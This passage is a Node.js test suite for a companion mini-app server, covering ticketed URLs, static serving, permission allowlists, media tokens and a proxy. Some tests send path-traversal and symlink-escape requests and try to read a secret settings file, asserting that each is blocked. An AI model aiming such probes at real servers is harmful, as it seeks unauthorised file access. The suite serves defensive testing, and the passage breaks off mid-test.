import assert from 'node:assert/strict';
import { mkdtemp, mkdir, readFile, rm, symlink, writeFile } from 'node:fs/promises';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import path from 'node:path';
import test from 'node:test';
import vm from 'node:vm';
import { runtimeFor } from '../../companion/apps/runtime.mjs';
import { writeState } from '../../companion/companion.mjs';
import { RubatoPiBridge } from '../src/bridge.mjs';
import { revokeMediaTokens, serveApp } from '../src/companion/apps.mjs';
import { createCompanionService, handleCompanionRequest } from '../src/companion/service.mjs';
import {
  parseRoomWallpaper,
  sanitizeAppThemeCss,
  scopePortalCss,
  scopeRoomCss,
} from '../overlay/packages/shared/src/rubatoCompanionApps.ts';

const get = (url, init) => serveApp(new Request(new URL(url, 'http://local'), init));
async function setup(t, spec = {}) {
  const dir = await mkdtemp(path.join(tmpdir(), 'mini-app-'));
  const home = path.join(dir, 'home');
  const env = { HOME: dir, RUBATO_COMPANION_HOME: home, RUBATO_SCHEDULE_HOME: path.join(dir, 'schedule') };
  const root = path.join(home, 'apps', 'places');
  await mkdir(path.join(root, 'app'), { recursive: true });
  await writeFile(path.join(root, 'rubato-app.json'), JSON.stringify({ id: 'places', name: 'Places', mode: 'static', ...spec }));
  await writeFile(path.join(root, 'app/index.html'), '<h1>Places</h1>');
  writeState({ sessionId: 'room' }, env);
  const messages = [];
  const service = createCompanionService({ env, withEngine: (_, work) => work({
    list: async () => [{ sessionId: 'room', companion: true }], attach: async id => assert.equal(id, 'room'),
    command: async cmd => messages.push(cmd),
  }) });
  t.after(async () => { await runtimeFor(home).dispose(); await rm(dir, { recursive: true, force: true }); });
  const post = async (action, values = {}) => {
    const { headers, ...bodyValues } = values;
    const response = await handleCompanionRequest(service, new Request('http://127.0.0.1:4321/rubato/companion/apps', {
      method: 'POST',
      headers,
      body: JSON.stringify({ action, appId: 'places', companionId: 'segno', ...bodyValues }),
    }));
    const data = await response.json();
    if (!response.ok) throw new Error(data.error.message);
    return data;
  };
  const open = async () => {
    const { url } = await post('open');
    const redirect = await get(url);
    assert.equal(redirect.status, 303);
    assert.equal(redirect.headers.get('content-security-policy'), null);
    assert.equal(redirect.headers.get('access-control-allow-origin'), null);
    assert.match(redirect.headers.get('set-cookie'), /Max-Age=43200/);
    assert.equal((await get(url)).status, 401);
    return { base: redirect.headers.get('location'), cookie: redirect.headers.get('set-cookie').split(';')[0] };
  };
  return { post, messages, home, open, root, dir };
}

test('room launch, scoped tickets, open URLs, Range/MIME static serving and active session revocation', async t => {
  const { post, open, home, root } = await setup(t);
  const cards = [];
  const bridge = new RubatoPiBridge({ sessionStateDir: home, appendSessionMessage: async (...args) => cards.push(args) });
  t.after(() => bridge.close());
  bridge.directoryRows = async () => [{ sessionId: 'room', companion: true }];
  bridge.roomThread = async id => id === 'room' ? 'the-room' : null;
  bridge.backfillDetached = async () => {};
  const receipt = await post('launch');
  assert.equal(cards.length, 1);
  assert.equal(cards[0][0], 'the-room');
  assert.equal(cards[0][1].id, receipt.messageId);
  assert.equal(cards[0][1].text, '[[rubato-app:places]]');
  assert.equal(cards[0][1].context.records[0].kind, 'rubato-said');
  // Local bridge open returns both absolute loopback url and relative path; remote/UI open returns relative url + path.
  const localOpen = await post('open', { headers: { 'x-rubato-local-bridge': '1' } });
  assert.match(localOpen.url, /^http:\/\/127\.0\.0\.1:4321\/rubato\/companion-apps\/segno\/places\/\?__rubato_ticket=/);
  assert.match(localOpen.path, /^\/rubato\/companion-apps\/segno\/places\/\?__rubato_ticket=/);
  const uiOpen = await post('open');
  assert.equal(uiOpen.url, uiOpen.path);

  const { base, cookie } = await open();
  const preflight = await get(base + 'api', { method: 'OPTIONS', headers: {
    origin: 'http://127.0.0.1:4321', 'access-control-request-method': 'POST', 'access-control-request-headers': 'content-type,x-client',
  } });
  assert.equal(preflight.status, 204);
  assert.equal(preflight.headers.get('access-control-allow-origin'), 'http://127.0.0.1:4321');
  assert.equal(preflight.headers.get('access-control-allow-headers'), 'content-type,x-client');
  assert.equal((await get(base.replace('segno', 'other'))).status, 401);
  assert.equal((await get(base.replace('places', 'other'))).status, 401);
  const page = await get(base);
  assert.equal(page.status, 200);
  assert.equal(page.headers.get('content-security-policy'), null);
  assert.equal(page.headers.get('access-control-allow-origin'), null);
  assert.equal(page.headers.get('accept-ranges'), 'bytes');
  assert.equal(await page.text(), '<h1>Places</h1>');
  assert.equal((await get('/rubato/companion-apps/segno/places/', { headers: { cookie } })).status, 200);

  // Static Range (206 / 416) and common MIME types.
  await writeFile(path.join(root, 'app/clip.wav'), '0123456789');
  await writeFile(path.join(root, 'app/notes.md'), '# hi');
  await writeFile(path.join(root, 'app/spots.geojson'), '{}');
  const partial = await get(base + 'clip.wav', { headers: { range: 'bytes=2-5' } });
  assert.equal(partial.status, 206);
  assert.equal(partial.headers.get('content-type'), 'audio/wav');
  assert.equal(partial.headers.get('content-range'), 'bytes 2-5/10');
  assert.equal(await partial.text(), '2345');
  const suffix = await get(base + 'clip.wav', { headers: { range: 'bytes=-3' } });
  assert.equal(suffix.status, 206);
  assert.equal(await suffix.text(), '789');
  assert.equal((await get(base + 'clip.wav', { headers: { range: 'bytes=99-120' } })).status, 416);
  assert.equal((await get(base + 'notes.md')).headers.get('content-type'), 'text/markdown; charset=utf-8');
  assert.equal((await get(base + 'spots.geojson')).headers.get('content-type'), 'application/geo+json');

  const blocked = await get(base + '..%2fdata%2fprivate');
  assert.equal(blocked.status, 403);
  assert.match(await blocked.text(), /traversal/i);
  await post('remove');
  assert.equal((await get(base)).status, 401);
});

test('two companion homes can use the same app id without sharing tickets, files or pins', async t => {
  const { post, dir, open } = await setup(t);
  const other = path.join(dir, 'garden');
  const folder = path.join(other, 'apps', 'places');
  await mkdir(path.join(dir, '.rubato'), { recursive: true });
  await writeFile(path.join(dir, '.rubato/companions.json'), JSON.stringify({ companions: [
    { id: 'garden', title: 'Garden', memoryAgent: 'garden', home: other },
  ] }));
  await mkdir(folder, { recursive: true });
  await writeFile(path.join(folder, 'rubato-app.json'), JSON.stringify({ id: 'places', name: 'Garden', mode: 'static' }));
  await writeFile(path.join(folder, 'index.html'), 'Garden');
  const runtime = runtimeFor(other);
  t.after(() => runtime.dispose());
  const scope = { companionId: 'garden' };
  await post('pin', { ...scope, pinned: true });
  assert.equal((await post('get')).app.pinned, false);
  const { url } = await post('open', scope);
  const redirect = await get(url);
  const base = redirect.headers.get('location');
  assert.equal(await (await get(base)).text(), 'Garden');
  assert.equal((await get(base.replace('garden', 'segno'))).status, 401);
  assert.equal(await (await get((await open()).base)).text(), '<h1>Places</h1>');
});

test('local apps have ungated host stores (read/write/list/delete/base64/colon/schedules); non-local apps keep permissions seam', async t => {
  const { post, messages, home } = await setup(t, { permissions: [] });
  const host = async (method, params) => (await post('host', { method, params })).result;
  await host('home.write', { path: 'notes/n.md', text: 'note' });
  assert.equal(await readFile(path.join(home, 'notes/n.md'), 'utf8'), 'note');
  assert.equal(await host('home.read', { path: 'notes/n.md' }), 'note');
  if (process.platform !== 'win32') {
    await host('memory.write', { path: 'diary/2027-01-01T09:00.md', text: 'morning' });
    assert.equal(await host('memory.read', { path: 'diary/2027-01-01T09:00.md' }), 'morning');
  }
  await assert.rejects(host('data.read', { path: '../app/index.html' }), /relative/);
  for (const store of ['memory', 'data']) {
    await host(`${store}.write`, { path: 'entry.md', text: store });
    assert.equal(await host(`${store}.read`, { path: 'entry.md' }), store);
    const entries = await host(`${store}.list`, {});
    assert.ok(entries.some(e => e.name === 'entry.md' && e.type === 'file' && e.size === store.length && Number.isFinite(e.mtimeMs)));
  }
  // Base64 binary round-trip and delete.
  const rawBytes = Buffer.from([0, 1, 2, 255, 128]);
  await host('data.write', { path: 'img.bin', encoding: 'base64', data: rawBytes.toString('base64') });
  assert.equal(await host('data.read', { path: 'img.bin', encoding: 'base64' }), rawBytes.toString('base64'));
  await host('data.delete', { path: 'img.bin' });
  assert.equal((await host('data.list', {})).some(e => e.name === 'img.bin'), false);

  await host('message', { text: 'Add this place' });
  assert.match(messages[0].message, /Add this place/);
  const created = await host('schedule.create', { name: 'Daily', prompt: 'Update the list', schedule: { kind: 'daily', time: '09:00' } });
  const taskId = created.task?.id ?? created.id;
  assert.equal((await host('schedule.list'))[0].name, 'Daily');
  await host('schedule.update', { taskId, patch: { name: 'Morning Digest' } });
  assert.equal((await host('schedule.list'))[0].name, 'Morning Digest');
  await host('schedule.toggle', { taskId, enabled: false });
  assert.equal((await host('schedule.list'))[0].enabled, false);
  await host('schedule.delete', { taskId });
  assert.equal((await host('schedule.list')).length, 0);

  // Non-local marketplace app still enforces the v2 permissions allowlist seam.
  const remote = await setup(t, { source: { type: 'marketplace', id: 'pkg-1' }, permissions: ['home.write'] });
  const rhost = async (method, params) => (await remote.post('host', { method, params })).result;
  await rhost('home.write', { path: 'notes/ok.md', text: 'allowed' });
  await assert.rejects(rhost('home.read', { path: 'notes/ok.md' }), /Permission/);
  await assert.rejects(rhost('apps.list', {}), /Permission/);
  await assert.rejects(rhost('apps.url', { appId: 'places' }), /Permission/);
  await assert.rejects(rhost('room.get', {}), /Permission/);
  await assert.rejects(rhost('room.set', { defaultView: 'room' }), /Permission/);
  await assert.rejects(rhost('room.undo', {}), /Permission/);
  await assert.rejects(rhost('tabs.list', {}), /Permission/);
  await assert.rejects(rhost('tabs.set', { defaultTab: 'chat' }), /Permission/);

  // Local apps can read apps/room/tabs, get embed URLs, and update room/tabs via Host SDK methods.
  const listed = await host('apps.list', {});
  assert.equal(listed.apps.length, 1);
  assert.equal(listed.apps[0].id, 'places');
  assert.deepEqual(listed.room, {
    dock: ['places'],
    items: [{ id: 'app-places', kind: 'app', appId: 'places', x: 0, y: 0, w: 2, h: 2 }],
    shellAppId: null,
    defaultView: 'chat',
    canUndo: false,
  });
  assert.deepEqual(await host('room.get', {}), listed.room);

  const updatedRoom = await host('room.set', {
    dock: ['places'],
    items: [{ id: 'w-places', kind: 'widget', appId: 'places', x: 0, y: 0, w: 6, h: 4, title: 'Places' }],
    shellAppId: 'places',
    defaultView: 'room',
  });
  assert.equal(updatedRoom.shellAppId, 'places');
  assert.equal(updatedRoom.defaultView, 'room');
  assert.equal(updatedRoom.canUndo, true);
  assert.deepEqual(await host('room.get', {}), updatedRoom);

  const resetRoom = await host('room.undo', { reset: true });
  assert.equal(resetRoom.shellAppId, null);
  assert.equal(resetRoom.defaultView, 'room');

  const undoneRoom = await host('room.undo', {});
  assert.equal(undoneRoom.defaultView, 'chat');
  assert.equal(undoneRoom.canUndo, false);

  // apps.url issues a fresh scoped one-use ticket URL for embedding any app in an iframe.
  const embed = await host('apps.url', { appId: 'places' });
  assert.equal(embed.app.id, 'places');
  assert.match(embed.url, /^\/rubato\/companion-apps\/segno\/places\/\?__rubato_ticket=/);
  const embedRedirect = await get(embed.url);
  assert.equal(embedRedirect.status, 303);
  const embedBase = embedRedirect.headers.get('location');
  assert.equal(await (await get(embedBase)).text(), '<h1>Places</h1>');
  assert.equal((await get(embed.url)).status, 401);

  assert.deepEqual(listed.tabs, [
    { id: 'chat', kind: 'chat', label: 'Chat' },
    { id: 'apps', kind: 'apps', label: 'Mini apps' },
  ]);
  assert.equal(listed.defaultTab, 'chat');
  assert.deepEqual(await host('tabs.list', {}), { tabs: listed.tabs, defaultTab: 'chat' });

  const customTabs = [
    { id: 'places', kind: 'app', label: 'Places', appId: 'places', icon: '📍' },
    { id: 'chat', kind: 'chat', label: 'Chat' },
  ];
  assert.deepEqual(await host('tabs.set', { tabs: customTabs, defaultTab: 'places' }), {
    tabs: customTabs,
    defaultTab: 'places',
  });
  assert.deepEqual(await host('tabs.list', {}), { tabs: customTabs, defaultTab: 'places' });

  // Management route set_tabs and list return the same tab state.
  const managed = await post('set_tabs', { appId: undefined, tabs: null });
  assert.deepEqual(managed, {
    tabs: [
      { id: 'chat', kind: 'chat', label: 'Chat' },
      { id: 'apps', kind: 'apps', label: 'Mini apps' },
    ],
    defaultTab: 'chat',
  });
  const afterReset = await post('list', { appId: undefined });
  assert.deepEqual(afterReset.tabs, managed.tabs);
  assert.equal(afterReset.defaultTab, 'chat');

  // Non-local app with explicit tab/app permissions can use apps.list / tabs.list / tabs.set.
  const granted = await setup(t, {
    source: { type: 'marketplace', id: 'pkg-2' },
    permissions: ['apps.list', 'apps.url', 'room.get', 'room.set', 'room.undo', 'tabs.list', 'tabs.set'],
  });
  const ghost = async (method, params) => (await granted.post('host', { method, params })).result;
  assert.equal((await ghost('apps.list', {})).apps[0].id, 'places');
  assert.match((await ghost('apps.url', { appId: 'places' })).url, /__rubato_ticket=/);
  assert.equal((await ghost('room.get', {})).defaultView, 'chat');
  assert.equal((await ghost('room.set', { defaultView: 'room' })).defaultView, 'room');
  assert.equal((await ghost('room.undo', {})).defaultView, 'chat');
  assert.equal((await ghost('tabs.list', {})).defaultTab, 'chat');
  assert.equal((await ghost('tabs.set', { defaultTab: 'apps' })).defaultTab, 'apps');
});

test('companion _asset wallpaper route, _icon route with landsInside guards, and room.set wallpaper/customCss', async t => {
  const { post, open, home, root, dir } = await setup(t, { icon: 'assets/pin.svg' });
  const pngBytes = Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]);
  const svgBody = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/></svg>';
  await mkdir(path.join(home, 'assets'), { recursive: true });
  await writeFile(path.join(home, 'wallpaper.png'), pngBytes);
  await writeFile(path.join(home, 'assets', 'bg.webp'), Buffer.from('RIFF....WEBP'));
  await writeFile(path.join(home, 'assets', 'pattern.svg'), svgBody);
  await writeFile(path.join(home, 'settings.json'), '{"secret":true}');
  await mkdir(path.join(root, 'app', 'assets'), { recursive: true });
  await writeFile(path.join(root, 'app', 'assets', 'pin.svg'), svgBody);

  const outside = path.join(dir, 'outside.png');
  await writeFile(outside, pngBytes);
  await symlink(outside, path.join(home, 'escaped.png'));

  // Unauthenticated _asset and _icon requests are rejected with 401.
  assert.equal((await get('/rubato/companion-apps/segno/_icon/places')).status, 401);
  assert.equal((await get('/rubato/companion-apps/segno/_icon/places?__rubato_media=bogus')).status, 401);
  assert.equal((await get('/rubato/companion-apps/segno/_asset?path=wallpaper.png')).status, 401);
  assert.equal((await get('/rubato/companion-apps/segno/_asset?path=wallpaper.png&__rubato_media=bogus')).status, 401);

  // list and get expose scoped media tokens on app.iconUrl.
  const listed = await post('list', { appId: undefined });
  assert.match(listed.apps[0].iconUrl, /^\/rubato\/companion-apps\/segno\/_icon\/places\?v=\d+&__rubato_media=[\w-]+$/);
  const fetchedApp = await post('get');
  assert.equal(fetchedApp.app.iconUrl, listed.apps[0].iconUrl);
  const segnoToken = new URL(listed.apps[0].iconUrl, 'http://local').searchParams.get('__rubato_media');
  assert.ok(segnoToken);

  // _icon serves custom app icon repeatedly with the reusable media token and sandboxes SVG.
  const iconRes = await get(listed.apps[0].iconUrl);
  assert.equal(iconRes.status, 200);
  assert.equal(iconRes.headers.get('content-type'), 'image/svg+xml');
  assert.equal(iconRes.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(iconRes.headers.get('content-security-policy'), 'sandbox');
  assert.equal(await iconRes.text(), svgBody);
  assert.equal((await get(listed.apps[0].iconUrl)).status, 200);
  assert.equal((await get(`/rubato/companion-apps/segno/_icon/missing?__rubato_media=${segnoToken}`)).status, 404);

  // set_room and undo_shell attach scoped media tokens to room.wallpaperUrl for companion-home images.
  const withPng = await post('set_room', { appId: undefined, wallpaper: 'wallpaper.png' });
  assert.match(withPng.room.wallpaperUrl, /^\/rubato\/companion-apps\/segno\/_asset\?path=wallpaper\.png&__rubato_media=[\w-]+$/);
  const wpPng = await get(withPng.room.wallpaperUrl);
  assert.equal(wpPng.status, 200);
  assert.equal(wpPng.headers.get('content-type'), 'image/png');
  assert.equal(wpPng.headers.get('x-content-type-options'), 'nosniff');
  assert.deepEqual(Buffer.from(await wpPng.arrayBuffer()), pngBytes);
  // Reusable across reloads (not a one-use ticket).
  assert.equal((await get(withPng.room.wallpaperUrl)).status, 200);

  const withWebp = await post('set_room', { appId: undefined, wallpaper: 'assets/bg.webp' });
  const wpWebp = await get(withWebp.room.wallpaperUrl);
  assert.equal(wpWebp.status, 200);
  assert.equal(wpWebp.headers.get('content-type'), 'image/webp');

  // list also includes authenticated room.wallpaperUrl; undo_shell restores previous wallpaperUrl.
  const listedStyled = await post('list', { appId: undefined });
  assert.equal(listedStyled.room.wallpaperUrl, withWebp.room.wallpaperUrl);
  const undonePng = await post('undo_shell', { appId: undefined });
  assert.equal(undonePng.room.wallpaper, 'wallpaper.png');
  assert.equal((await get(undonePng.room.wallpaperUrl)).status, 200);
  const resetClean = await post('undo_shell', { appId: undefined, reset: true });
  assert.equal('wallpaperUrl' in resetClean.room, false);

  // Active app session cookie for the same companion/home is also accepted.
  const { cookie: segnoCookie } = await open();
  const wpViaCookie = await get('/rubato/companion-apps/segno/_asset?path=wallpaper.png', { headers: { cookie: segnoCookie } });
  assert.equal(wpViaCookie.status, 200);
  const iconViaCookie = await get('/rubato/companion-apps/segno/_icon/places', { headers: { cookie: segnoCookie } });
  assert.equal(iconViaCookie.status, 200);

  const wpSvg = await get(`/rubato/companion-apps/segno/_asset?path=assets/pattern.svg&__rubato_media=${segnoToken}`);
  assert.equal(wpSvg.status, 200);
  assert.equal(wpSvg.headers.get('content-security-policy'), 'sandbox');

  // Authenticated _asset still blocks traversal, symlinks outside home, and non-image secrets.
  assert.equal((await get(`/rubato/companion-apps/segno/_asset?path=../outside.png&__rubato_media=${segnoToken}`)).status, 400);
  assert.equal((await get(`/rubato/companion-apps/segno/_asset?path=escaped.png&__rubato_media=${segnoToken}`)).status, 403);
  assert.equal((await get(`/rubato/companion-apps/segno/_asset?path=settings.json&__rubato_media=${segnoToken}`)).status, 403);
  assert.equal((await get(`/rubato/companion-apps/segno/_asset?path=missing.png&__rubato_media=${segnoToken}`)).status, 404);

  // Cross-companion isolation: companion A token/cookie cannot fetch companion B's _asset or _icon, and vice versa.
  const otherHome = path.join(dir, 'garden');
  const otherAppDir = path.join(otherHome, 'apps', 'places');
  await mkdir(path.join(dir, '.rubato'), { recursive: true });
  await writeFile(path.join(dir, '.rubato', 'companions.json'), JSON.stringify({
    companions: [{ id: 'garden', title: 'Garden', memoryAgent: 'garden', home: otherHome }],
  }));
  await mkdir(path.join(otherAppDir, 'app'), { recursive: true });
  await writeFile(path.join(otherAppDir, 'rubato-app.json'), JSON.stringify({ id: 'places', name: 'Garden', mode: 'static', icon: 'icon.svg' }));
  await writeFile(path.join(otherAppDir, 'app', 'index.html'), '<h1>Garden</h1>');
  await writeFile(path.join(otherAppDir, 'icon.svg'), '<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10"/></svg>');
  await writeFile(path.join(otherHome, 'garden-wall.png'), pngBytes);
  const otherRuntime = runtimeFor(otherHome);
  t.after(() => otherRuntime.dispose());

  const gardenList = await post('list', { companionId: 'garden', appId: undefined });
  const gardenRoom = await post('set_room', { companionId: 'garden', appId: undefined, wallpaper: 'garden-wall.png' });
  const gardenToken = new URL(gardenList.apps[0].iconUrl, 'http://local').searchParams.get('__rubato_media');
  assert.ok(gardenToken);
  assert.notEqual(gardenToken, segnoToken);
  assert.equal((await get(gardenList.apps[0].iconUrl)).status, 200);
  assert.equal((await get(gardenRoom.room.wallpaperUrl)).status, 200);
  // Segno token/cookie cannot read Garden _asset or _icon.
  assert.equal((await get(`/rubato/companion-apps/garden/_asset?path=garden-wall.png&__rubato_media=${segnoToken}`)).status, 401);
  assert.equal((await get(`/rubato/companion-apps/garden/_icon/places?__rubato_media=${segnoToken}`)).status, 401);
  assert.equal((await get('/rubato/companion-apps/garden/_asset?path=garden-wall.png', { headers: { cookie: segnoCookie } })).status, 401);
  assert.equal((await get('/rubato/companion-apps/garden/_icon/places', { headers: { cookie: segnoCookie } })).status, 401);
  // Garden token cannot read Segno _asset or _icon.
  assert.equal((await get(`/rubato/companion-apps/segno/_asset?path=wallpaper.png&__rubato_media=${gardenToken}`)).status, 401);
  assert.equal((await get(`/rubato/companion-apps/segno/_icon/places?__rubato_media=${gardenToken}`)).status, 401);

  // Host SDK room.set forwards wallpaper & customCss and room.undo restores
  const host = async (method, params) => (await post('host', { method, params })).result;
  const styled = await host('room.set', {
    wallpaper: 'assets/bg.webp',
    customCss: '.room-dock { gap: 24px; }',
  });
  assert.equal(styled.wallpaper, 'assets/bg.webp');
  assert.match(styled.wallpaperUrl, /^\/rubato\/companion-apps\/segno\/_asset\?path=assets%2Fbg\.webp&__rubato_media=[\w-]+$/);
  assert.equal((await get(styled.wallpaperUrl)).status, 200);
  assert.equal(styled.customCss, '.room-dock { gap: 24px; }');
  const undone = await host('room.undo', {});
  assert.equal('wallpaper' in undone, false);
  assert.equal('wallpaperUrl' in undone, false);
  assert.equal('customCss' in undone, false);

  // Revoking media tokens invalidates existing tokens immediately.
  revokeMediaTokens('segno', home);
  assert.equal((await get(listed.apps[0].iconUrl)).status, 401);
  assert.equal((await get(gardenList.apps[0].iconUrl)).status, 200);
});

test('proxy forwards upstream auth/cookies/CSP/redirects while stripping only Rubato gateway credentials and resolving file URLs', async t => {
  const local = await setup(t, { mode: 'server', command: 'node server.mjs', healthcheck: '/health' });
  await writeFile(path.join(local.root, 'app/server.mjs'), `import http from 'node:http';
    http.createServer((req,res) => { if(req.url === '/health') return res.end('ready'); req.pipe(res); })
      .listen(Number(process.env.PORT), process.env.HOST);`);
  // apps.url ensures a stopped server app is started before issuing its scoped ticket URL.
  const serverEmbed = (await local.post('host', { method: 'apps.url', params: { appId: 'places' } })).result;
  assert.equal(serverEmbed.app.status, 'running');
  assert.match(serverEmbed.url, /^\/rubato\/companion-apps\/segno\/places\/\?__rubato_ticket=/);
  const serverEmbedRedir = await get(serverEmbed.url);
  assert.equal(serverEmbedRedir.status, 303);
  assert.equal(await (await get(serverEmbedRedir.headers.get('location') + 'ping', { method: 'POST', body: 'pong' })).text(), 'pong');

  const { base } = await local.open();
  assert.equal(await (await get(base + 'echo', { method: 'POST', body: 'hello' })).text(), 'hello');
  const socket = await get(base + 'chat?q=1', { headers: { upgrade: 'websocket' } });
  assert.match(socket.socket, /^ws:\/\/127\.0\.0\.1:\d+\/chat\?q=1$/);
  socket.release();

  const upstream = createServer((req, res) => {
    if (req.url === '/base/go-login') {
      res.writeHead(302, { location: '/login?next=/base' });
      return res.end();
    }
    if (req.url === '/base/go-ext') {
      res.writeHead(302, { location: 'https://accounts.example.com/oauth' });
      return res.end();
    }
    res.writeHead(200, {
      'content-type': 'application/json',
      'set-cookie': 'app_sid=xyz; Path=/',
      'access-control-allow-credentials': 'true',
      'content-security-policy': "default-src 'self'",
      refresh: '30',
    });
    res.end(JSON.stringify({ path: req.url, headers: req.headers }));
  });
  await new Promise(resolve => upstream.listen(0, '127.0.0.1', resolve));
  t.after(() => upstream.close());
  const port = upstream.address().port;
  const external = await setup(t, { mode: 'url', url: `http://127.0.0.1:${port}/base?start=true` });
  const session = await external.open();
  assert.equal((await (await get(session.base)).json()).path, '/base?start=true');
  const proxied = await get(session.base + 'list?q=abc', { headers: {
    cookie: `${session.cookie}; t3_session=secret; app_sid=xyz`,
    authorization: 'Bearer app-token',
    referer: 'http://local/app',
    dpop: 'gateway-dpop',
    'x-rubato-token': 'gateway-header',
  } });
  assert.equal(proxied.headers.get('set-cookie'), 'app_sid=xyz; Path=/');
  assert.equal(proxied.headers.get('access-control-allow-credentials'), 'true');
  assert.equal(proxied.headers.get('content-security-policy'), "default-src 'self'");
  assert.equal(proxied.headers.get('refresh'), '30');
  assert.equal(proxied.headers.get('access-control-allow-origin'), null);
  const seen = await proxied.json();
  assert.equal(seen.path, '/base/list?q=abc');
  assert.equal(seen.headers.cookie, 'app_sid=xyz');
  assert.equal(seen.headers.authorization, 'Bearer app-token');
  assert.equal(seen.headers.referer, 'http://local/app');
  assert.equal(seen.headers.dpop, undefined);
  assert.equal(seen.headers['x-rubato-token'], undefined);

  // Redirects: same-origin root escape (/login) and external OAuth redirect both work cleanly.
  const loginRedir = await get(session.base + 'go-login');
  assert.equal(loginRedir.status, 302);
  assert.equal(loginRedir.headers.get('location'), `${session.base}__rubato_root__/login?next=/base`);
  const loginPage = await (await get(loginRedir.headers.get('location'))).json();
  assert.equal(loginPage.path, '/login?next=/base');
  const extRedir = await get(session.base + 'go-ext');
  assert.equal(extRedir.status, 302);
  assert.equal(extRedir.headers.get('location'), 'https://accounts.example.com/oauth');

  // File-like URL endpoint preserves /app/index.html at entry and resolves sibling main.js to /app/main.js.
  const fileUrl = await setup(t, { mode: 'url', url: `http://127.0.0.1:${port}/app/index.html` });
  const fileSession = await fileUrl.open();
  assert.equal((await (await get(fileSession.base)).json()).path, '/app/index.html');
  assert.equal((await (await get(fileSession.base + 'main.js')).json()).path, '/app/main.js');

  // Upstream failure returns informative 502 error text instead of an empty body.
  const dead = await setup(t, { mode: 'url', url: 'http://127.0.0.1:1/' });
  const deadSession = await dead.open();
  const failed = await get(deadSession.base);
  assert.equal(failed.status, 502);
  assert.ok((await failed.text()).length > 0);
});

test('optional SDK delivers theme changes and RPC results on desktop and React Native', async () => {
  const script = await (await get('/rubato/companion-apps/_sdk.js')).text();
  const kitResponse = await get('/rubato/companion-apps/_kit.css');
  assert.equal(kitResponse.status, 200);
  assert.match(kitResponse.headers.get('content-type'), /text\/css/);
  const kitCss = await kitResponse.text();
  for (const token of ['--background', '--foreground', '--card', '.r-card', '.r-widget', '.r-btn', '.r-btn-primary', '.r-input', '.r-badge', '.r-header', '.r-stack', '.r-row']) {
    assert.ok(kitCss.includes(token), `expected _kit.css to include ${token}`);
  }
  for (const mobile of [false, true]) {
    const window = new EventTarget(), document = new EventTarget();
    const cssVars = new Map();
    const attrs = new Map();
    const classes = new Set();
    document.documentElement = {
      setAttribute: (k, v) => attrs.set(k, v),
      classList: { toggle: (name, on) => (on ? classes.add(name) : classes.delete(name)) },
      style: { setProperty: (k, v) => cssVars.set(k, v) },
    };
    const dispatch = data => (mobile ? document : window).dispatchEvent(new MessageEvent('message', { data }));
    const seen = [];
    const reply = ({ id, method, params }) => {
      seen.push({ method, params: JSON.parse(JSON.stringify(params)) });
      dispatch({ type: 'rubato-result', id, result: method === 'theme' ? { mode: 'dark', palette: 'nocturne', colors: { background: 'oklch(0.242 0.015 280)' } } : 'ok' });
    };
    window.parent = { postMessage: reply };
    if (mobile) window.ReactNativeWebView = { postMessage: text => reply(JSON.parse(text)) };
    vm.runInNewContext(script, { window, document, clearTimeout, setTimeout });
    const colors = [];
    const unsubscribe = window.RubatoApp.onTheme(theme => colors.push(theme.mode));
    assert.equal(await window.RubatoApp.request('data.read', { path: 'x' }), 'ok');
    assert.equal(await window.RubatoApp.apps.list(), 'ok');
    assert.equal(await window.RubatoApp.apps.open({ appId: 'places', mode: 'split' }), 'ok');
    assert.equal(await window.RubatoApp.apps.open('places'), 'ok');
    assert.equal(await window.RubatoApp.apps.open('places', { mode: 'fullscreen' }), 'ok');
    assert.equal(await window.RubatoApp.apps.url('places'), 'ok');
    assert.equal(await window.RubatoApp.room.get(), 'ok');
    assert.equal(await window.RubatoApp.room.set({ defaultView: 'room' }), 'ok');
    assert.equal(await window.RubatoApp.room.undo({ reset: true }), 'ok');
    assert.equal(await window.RubatoApp.tabs.list(), 'ok');
    assert.equal(await window.RubatoApp.tabs.set({ defaultTab: 'chat' }), 'ok');
    dispatch({ type: 'rubato-theme', theme: { mode: 'light', palette: 'ocean', colors: { background: 'oklch(0.974 0.003 242)' } } });
    unsubscribe();
    assert.deepEqual(colors, ['dark', 'light']);
    assert.equal(attrs.get('data-theme'), 'light');
    assert.equal(attrs.get('data-palette'), 'ocean');
    assert.equal(classes.has('dark'), false);
    assert.equal(cssVars.get('--background'), 'oklch(0.974 0.003 242)');
    assert.deepEqual(seen.filter(c => c.method !== 'theme' && c.method !== 'data.read'), [
      { method: 'apps.list', params: {} },
      { method: 'apps.open', params: { appId: 'places', mode: 'split' } },
      { method: 'apps.open', params: { appId: 'places' } },
      { method: 'apps.open', params: { appId: 'places', mode: 'fullscreen' } },
      { method: 'apps.url', params: { appId: 'places' } },
      { method: 'room.get', params: {} },
      { method: 'room.set', params: { defaultView: 'room' } },
      { method: 'room.undo', params: { reset: true } },
      { method: 'tabs.list', params: {} },
      { method: 'tabs.set', params: { defaultTab: 'chat' } },
    ]);
  }
});

test('local-bridge list/get/validate return canonical Room paths while UI and Host SDK omit filesystem paths', async t => {
  const { post, home, dir } = await setup(t);
  const gardenHome = path.join(dir, 'garden');
  await mkdir(path.join(dir, '.rubato'), { recursive: true });
  await writeFile(path.join(dir, '.rubato/companions.json'), JSON.stringify({ companions: [
    { id: 'garden', title: 'Garden', memoryAgent: 'garden', home: gardenHome },
  ] }));
  t.after(() => runtimeFor(gardenHome).dispose());

  const localHeaders = { 'x-rubato-local-bridge': '1' };
  const localList = await post('list', { appId: undefined, headers: localHeaders });
  assert.equal(localList.companionId, 'segno');
  assert.equal(localList.companionHome, home);
  assert.equal(localList.appsRoot, path.join(home, 'apps'));
  assert.match(localList.skillPath, /companion[\\/]skills[\\/]companion-apps[\\/]SKILL\.md$/);
  assert.match(await readFile(localList.skillPath, 'utf8'), /^# Room and Room apps$/m);

  const localGet = await post('get', { headers: localHeaders });
  assert.equal(localGet.companionId, 'segno');
  assert.equal(localGet.appsRoot, path.join(home, 'apps'));
  assert.equal(localGet.appDir, path.join(home, 'apps', 'places'));

  const localValidate = await post('validate', { headers: localHeaders });
  assert.equal(localValidate.appDir, path.join(home, 'apps', 'places'));

  // Non-default companion resolves its own canonical home and appsRoot.
  const gardenList = await post('list', { companionId: 'garden', appId: undefined, headers: localHeaders });
